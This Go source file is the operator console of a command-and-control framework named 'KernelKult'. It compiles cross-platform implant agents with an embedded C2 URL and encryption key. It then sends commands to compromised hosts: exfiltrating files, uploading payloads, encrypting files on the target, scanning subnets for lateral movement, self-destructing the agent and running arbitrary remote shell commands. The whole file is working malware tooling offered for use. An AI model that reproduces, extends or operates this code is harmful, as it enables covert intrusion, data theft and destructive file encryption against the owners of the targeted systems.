package cli

import (
	"bytes"
	"encoding/json"
	"fmt"
	"log"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"

	"github.com/chzyer/readline"
)

// --- Mode Constants ---
const (
	ModeMain  = "main"
	ModeBuild = "build"
	ModeC2    = "c2"
	ModeAgent = "agent"
)

// --- Build Configuration ---
type BuildConfig struct {
	Target     string
	Tunnel     string
	Encryption string
	Key        string
	Output     string
}

func NewBuildConfig() *BuildConfig {
	return &BuildConfig{
		Target:     "linux",
		Encryption: "aes",
		Key:        "",
		Output:     "agent",
	}
}

// --- Console holds all shared state ---
type Console struct {
	rl          *readline.Instance
	projectRoot string

	mode        string
	activeAgent string
	buildCfg    *BuildConfig

	c2Port int
	c2Mode *C2Mode

	waiting    bool
	spinnerIdx int
}

// NewConsole creates the unified dashboard.
func NewConsole(projectRoot string) *Console {
	c := &Console{
		projectRoot: projectRoot,
		mode:        ModeMain,
		buildCfg:    NewBuildConfig(),
		c2Port:      5000,
	}
	c.c2Mode = NewC2Mode(c)
	return c
}

func (c *Console) Cleanup() {
	c.c2Mode.StopAll()
}

// Run starts the console loop.
func (c *Console) Run() {
	var err error
	c.rl, err = readline.NewEx(&readline.Config{
		Prompt:          "Kernel@main ~ ",
		HistoryFile:     "/tmp/kernelkult_history",
		InterruptPrompt: "^C",
		EOFPrompt:       "exit",
	})
	if err != nil {
		log.Fatalf("[!] Failed to initialize console: %v", err)
	}
	defer c.rl.Close()
	defer c.Cleanup()

	c.printBanner()
	go c.pullShellOutput()

	for {
		line, err := c.rl.Readline()
		if err != nil {
			break
		}
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}

		switch c.mode {
		case ModeMain:
			if c.handleMain(line) {
				return
			}
		case ModeBuild:
			c.handleBuild(line)
		case ModeC2:
			c.c2Mode.HandleCommand(line)
		case ModeAgent:
			c.handleAgent(line)
		}
	}
}

func (c *Console) printBanner() {
	fmt.Println(`
  +--------------------------------------------------+
  |         KERNELKULT C2 FRAMEWORK v2.0              |
  |         Architecture: Go + Rust                   |
  |         designed by ash7x                         |
  +--------------------------------------------------+
  [*] Type 'help' for available commands.`)
}

func (c *Console) setMode(mode string) {
	c.mode = mode
	switch mode {
	case ModeMain:
		c.rl.SetPrompt("Kernel@main ~ ")
	case ModeBuild:
		c.rl.SetPrompt("Kernel@build ~ ")
	case ModeC2:
		c.rl.SetPrompt("Kernel@c2 ~ ")
	case ModeAgent:
		c.rl.SetPrompt(fmt.Sprintf("Kernel@agent%s $ ", c.activeAgent))
	}
}

// ========================================================
// MODE: MAIN
// ========================================================

func (c *Console) handleMain(line string) bool {
	parts := strings.Fields(line)
	cmd := parts[0]

	switch {
	case line == "help" || line == "?":
		fmt.Println(`
  COMMAND          DESCRIPTION
  -------          -----------
  enter build      Switch to build mode (agent configuration & compilation)
  enter c2         Switch to C2 mode (agent management & operations)
  exit             Exit the KernelKult console
  help             Show this help message`)

	case line == "enter build":
		fmt.Println("[*] Entering build mode...")
		c.setMode(ModeBuild)

	case line == "enter c2":
		fmt.Println("[*] Entering C2 mode...")
		c.setMode(ModeC2)

	case cmd == "exit" || cmd == "quit":
		fmt.Println("[*] Shutting down...")
		c.Cleanup()
		fmt.Println("Goodbye.")
		return true

	default:
		fmt.Printf("[-] Unknown command: %s. Type 'help' for usage.\n", line)
	}
	return false
}

// ========================================================
// MODE: BUILD
// ========================================================

func (c *Console) handleBuild(line string) {
	parts := strings.Fields(line)
	if len(parts) == 0 {
		return
	}
	cmd := parts[0]

	switch {
	case line == "help" || line == "?":
		fmt.Println(`
  COMMAND                            DESCRIPTION
  -------                            -----------
  set target <windows|linux|macos>   Set target platform
  set tunnel <url>                   Set C2 URL (tunnel endpoint)
  set encryption <xor|aes>           Set encryption method
  set key <string>                   Set encryption key (hex)
  set output <filename>              Set output binary name
  show config                        Display current build configuration
  build                              Compile agent with current config
  back                               Return to main mode
  help                               Show this help message`)

	case cmd == "set" && len(parts) >= 3:
		c.buildSet(parts[1], strings.Join(parts[2:], " "))

	case line == "show config":
		c.buildShowConfig()

	case line == "build":
		c.buildAgent()

	case cmd == "back":
		fmt.Println("[*] Returning to main mode.")
		c.setMode(ModeMain)

	default:
		fmt.Printf("[-] Unknown build command: %s\n", line)
	}
}

func (c *Console) buildSet(key, value string) {
	switch key {
	case "target":
		if value != "windows" && value != "linux" && value != "macos" {
			fmt.Println("[-] Valid targets: windows, linux, macos")
			return
		}
		c.buildCfg.Target = value
		fmt.Printf("[+] Target set to: %s\n", value)
	case "tunnel":
		c.buildCfg.Tunnel = value
		fmt.Printf("[+] Tunnel set to: %s\n", value)
	case "encryption":
		if value != "aes" && value != "xor" {
			fmt.Println("[-] Valid encryption modes: aes, xor")
			return
		}
		c.buildCfg.Encryption = value
		fmt.Printf("[+] Encryption set to: %s\n", value)
	case "key":
		c.buildCfg.Key = value
		fmt.Printf("[+] Key set.\n")
	case "output":
		c.buildCfg.Output = value
		fmt.Printf("[+] Output set to: %s\n", value)
	default:
		fmt.Printf("[-] Unknown setting: %s\n", key)
	}
}

func (c *Console) buildShowConfig() {
	ext := ""
	switch c.buildCfg.Target {
	case "windows":
		ext = ".exe"
	}

	keyDisplay := c.buildCfg.Key
	if keyDisplay == "" {
		keyDisplay = "auto-generated"
	}

	fmt.Printf(`
  Build Configuration:
  --------------------
  Target:      %s
  Tunnel:      %s
  Encryption:  %s
  Key:         %s
  Output:      %s%s
`, c.buildCfg.Target, c.buildCfg.Tunnel, c.buildCfg.Encryption, keyDisplay, c.buildCfg.Output, ext)
}

func (c *Console) buildAgent() {
	if c.buildCfg.Tunnel == "" {
		fmt.Println("[-] Tunnel URL is required. Use: set tunnel <url>")
		return
	}

	agentDir := filepath.Join(c.projectRoot, "agent")
	configPath := filepath.Join(agentDir, "src", "config.rs")
	distDir := filepath.Join(c.projectRoot, "dist")

	triple := ""
	ext := ""
	switch c.buildCfg.Target {
	case "windows":
		triple = "x86_64-pc-windows-gnu"
		ext = ".exe"
	case "linux":
		triple = "x86_64-unknown-linux-gnu"
	case "macos":
		triple = "x86_64-apple-darwin"
	}

	encKey := c.buildCfg.Key
	if encKey == "" {
		seed := time.Now().UnixNano()
		keyBytes := make([]byte, 32)
		for i := range keyBytes {
			keyBytes[i] = byte((seed >> (int64(i) % 8)) & 0xFF)
			seed = seed*6364136223846793005 + 1
		}
		for _, b := range keyBytes {
			encKey += fmt.Sprintf("%02x", b)
		}
		fmt.Printf("[+] Generated encryption key: %s\n", encKey)
	}

	fmt.Println("[*] Patching agent configuration...")
	configData, err := os.ReadFile(configPath)
	if err != nil {
		fmt.Printf("[!] Failed to read config: %v\n", err)
		return
	}
	original := string(configData)

	patched := strings.Replace(original, "{{C2_URL}}", c.buildCfg.Tunnel, 1)
	patched = strings.Replace(patched, "{{ENCRYPTION_MODE}}", c.buildCfg.Encryption, 1)
	patched = strings.Replace(patched, "{{ENCRYPTION_KEY}}", encKey, 1)

	if err := os.WriteFile(configPath, []byte(patched), 0644); err != nil {
		fmt.Printf("[!] Failed to patch config: %v\n", err)
		return
	}

	fmt.Printf("[*] Ensuring Rust target: %s\n", triple)
	exec.Command("rustup", "target", "add", triple).Run()

	fmt.Printf("[*] Building agent for %s (%s)... ", c.buildCfg.Target, triple)
	buildCmd := exec.Command("cargo", "build", "--release", "--target", triple)
	buildCmd.Dir = agentDir

	// Force static linking for windows-gnu to avoid missing DLL errors
	if c.buildCfg.Target == "windows" {
		buildCmd.Env = append(os.Environ(), "RUSTFLAGS=-C link-args=-static")
	}

	var outBuf bytes.Buffer
	buildCmd.Stdout = &outBuf
	buildCmd.Stderr = &outBuf

	buildErr := buildCmd.Run()

	os.WriteFile(configPath, []byte(original), 0644)

	if buildErr != nil {
		fmt.Println("FAILED")
		fmt.Printf("[!] Build failed with output:\n%s\n", outBuf.String())
		return
	}
	fmt.Println("DONE")

	os.MkdirAll(distDir, 0755)
	srcBin := filepath.Join(agentDir, "target", triple, "release", "kernelkult-agent"+ext)
	dstBin := filepath.Join(distDir, c.buildCfg.Output+ext)

	data, err := os.ReadFile(srcBin)
	if err != nil {
		fmt.Printf("[!] Binary not found: %v\n", err)
		return
	}
	if err := os.WriteFile(dstBin, data, 0755); err != nil {
		fmt.Printf("[!] Failed to write output: %v\n", err)
		return
	}

	fmt.Printf("[+] Build successful: %s\n", dstBin)
}

// ========================================================
// MODE: AGENT
// ========================================================

func (c *Console) handleAgent(line string) {
	parts := strings.Fields(line)
	if len(parts) == 0 {
		return
	}
	cmd := parts[0]

	switch {
	case line == "help" || line == "?":
		fmt.Println(`
  SPECIAL COMMANDS (handled locally):
  -------                              -----------
  exfil <remote_path>                  Exfiltrate file from target
  upload <local> <remote>              Upload file to target
  delete agent                         Remove agent and self-destruct
  encrypt <path>                       Encrypt file on target
  pivot check                          Scan target subnet for hosts
  set pivot <ip>                       Set pivot target for lateral movement
  back                                 Return to C2 mode
  help                                 Show this help

  All other input is forwarded as a shell command to the agent.`)

	case cmd == "back" || cmd == "exit":
		// Close shell session via HTTP API
		c2URL := fmt.Sprintf("http://127.0.0.1:%d/admin/shell/push", c.c2Port)
		body, _ := json.Marshal(map[string]string{
			"agent_id": c.activeAgent,
			"cmd":      "exit",
		})
		http.Post(c2URL, "application/json", bytes.NewBuffer(body))

		fmt.Println("[*] Returning to C2 mode.")
		c.waiting = false
		c.setMode(ModeC2)

	default:
		// Forward commands to agent
		var finalCmd string
		trimmedLine := strings.TrimSpace(line)
		if trimmedLine == "" {
			return
		}

		parts := strings.Fields(trimmedLine)
		cmdName := parts[0]

		switch cmdName {
		case "exfil":
			path := strings.TrimSpace(strings.TrimPrefix(trimmedLine, "exfil"))
			if path == "" {
				fmt.Println("[!] Usage: exfil <remote_path>")
				return
			}
			fmt.Printf("[*] Executing: Exfiltration of %s\n", path)
			meta, _ := json.Marshal(map[string]interface{}{
				"type": "exfil",
				"args": path,
			})
			finalCmd = string(meta)

		case "upload":
			if len(parts) < 3 {
				fmt.Println("[!] Usage: upload <local> <remote>")
				return
			}
			localSource := parts[1]
			remoteDest := strings.TrimSpace(strings.TrimPrefix(trimmedLine, "upload "+localSource))

			// 1. Stage file in offerings
			filename := filepath.Base(localSource)
			data, err := os.ReadFile(localSource)
			if err != nil {
				fmt.Printf("[!] Failed to read local file: %v\n", err)
				return
			}

			offeringDir := filepath.Join(c.projectRoot, "offerings")
			os.MkdirAll(offeringDir, 0755)
			offeringPath := filepath.Join(offeringDir, filename)

			if err := os.WriteFile(offeringPath, data, 0644); err != nil {
				fmt.Printf("[!] Failed to stage file in offerings: %v\n", err)
				return
			}

			fmt.Printf("[*] Staged %s for download. Notifying agent...\n", filename)

			meta, _ := json.Marshal(map[string]interface{}{
				"type": "upload",
				"args": map[string]string{
					"local":  filename,
					"remote": remoteDest,
				},
			})
			finalCmd = string(meta)

		case "encrypt":
			path := strings.TrimSpace(strings.TrimPrefix(trimmedLine, "encrypt"))
			if path == "" {
				fmt.Println("[!] Usage: encrypt <path>")
				return
			}
			fmt.Printf("[*] Executing: Encryption of %s\n", path)
			meta, _ := json.Marshal(map[string]interface{}{
				"type": "crypt",
				"args": path,
			})
			finalCmd = string(meta)

		case "delete":
			if len(parts) >= 2 && parts[1] == "agent" {
				fmt.Println("[*] Executing: Agent Self-Destruct")
				meta, _ := json.Marshal(map[string]interface{}{
					"type": "delete",
					"args": "",
				})
				finalCmd = string(meta)
			} else {
				finalCmd = line
			}

		case "pivot":
			if len(parts) >= 2 && parts[1] == "check" {
				fmt.Println("[*] Executing: Pivot Subnet Scan")
				meta, _ := json.Marshal(map[string]interface{}{
					"type": "pivot_scan",
					"args": "auto",
				})
				finalCmd = string(meta)
			} else {
				finalCmd = line
			}

		case "set":
			if len(parts) >= 3 && parts[1] == "pivot" {
				fmt.Printf("[*] Setting lateral pivot target: %s\n", parts[2])
				return
			}
			finalCmd = line

		default:
			finalCmd = line
			// Correction for common Windows mistakes
			if line == "ls" {
				fmt.Println("[!] Tip: Target is Windows. Use 'dir' to list files.")
			} else if line == "cat" || strings.HasPrefix(line, "cat ") {
				fmt.Println("[!] Tip: Target is Windows. Use 'type' to view files.")
			} else if line == "ip config" {
				finalCmd = "ipconfig"
				fmt.Println("[*] Auto-correcting 'ip config' to 'ipconfig'...")
			}
		}

		c.waiting = true // Always wait for activity after sending
		c2URL := fmt.Sprintf("http://127.0.0.1:%d/admin/shell/push", c.c2Port)
		body, _ := json.Marshal(map[string]string{
			"agent_id": c.activeAgent,
			"cmd":      finalCmd,
		})
		http.Post(c2URL, "application/json", bytes.NewBuffer(body))
	}
}

func (c *Console) pullShellOutput() {
	spinnerFrames := []string{"⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"}

	for {
		if c.mode != ModeAgent || c.activeAgent == "" {
			time.Sleep(500 * time.Millisecond)
			continue
		}

		// Handle spinner if waiting
		if c.waiting {
			c.spinnerIdx = (c.spinnerIdx + 1) % len(spinnerFrames)
			// Print spinner on a fresh line if we just started waiting
			// or just overwrite the line if we can.
			fmt.Printf("\r\x1b[2K%s [*] Waiting cmd response... ", spinnerFrames[c.spinnerIdx])
		}

		pullURL := fmt.Sprintf("http://127.0.0.1:%d/admin/shell/pull?agent=%s", c.c2Port, c.activeAgent)
		resp, err := http.Get(pullURL)
		if err == nil && resp.StatusCode == 200 {
			var result struct {
				Output []string `json:"output"`
			}
			if err := json.NewDecoder(resp.Body).Decode(&result); err == nil && len(result.Output) > 0 {
				c.waiting = false      // Found output, stop spinner
				fmt.Print("\r\x1b[2K") // Clear the entire current line
				for _, out := range result.Output {
					fmt.Print(out)
				}
				c.rl.Refresh() // Redraw the prompt and existing input
			}
			resp.Body.Close()
		}

		if c.waiting {
			time.Sleep(150 * time.Millisecond) // Faster spin-loop
		} else {
			time.Sleep(400 * time.Millisecond) // Normal poll
		}
	}
}

// queueCommand interacts with the db directly because the console and C2 server
// both have access to SQLite with WAL enabled.
func (c *Console) queueCommand(cmdType, args string) {
	if c.c2Mode.db != nil {
		id, err := c.c2Mode.db.QueueCommand(c.activeAgent, cmdType, args)
		if err != nil {
			fmt.Printf("[!] Failed to queue command: %v\n", err)
		} else {
			fmt.Printf("[+] Command queued (ID: %d): %s %s\n", id, cmdType, args)
		}
	} else {
		fmt.Println("[-] C2 Server DB disconnected.")
	}
}
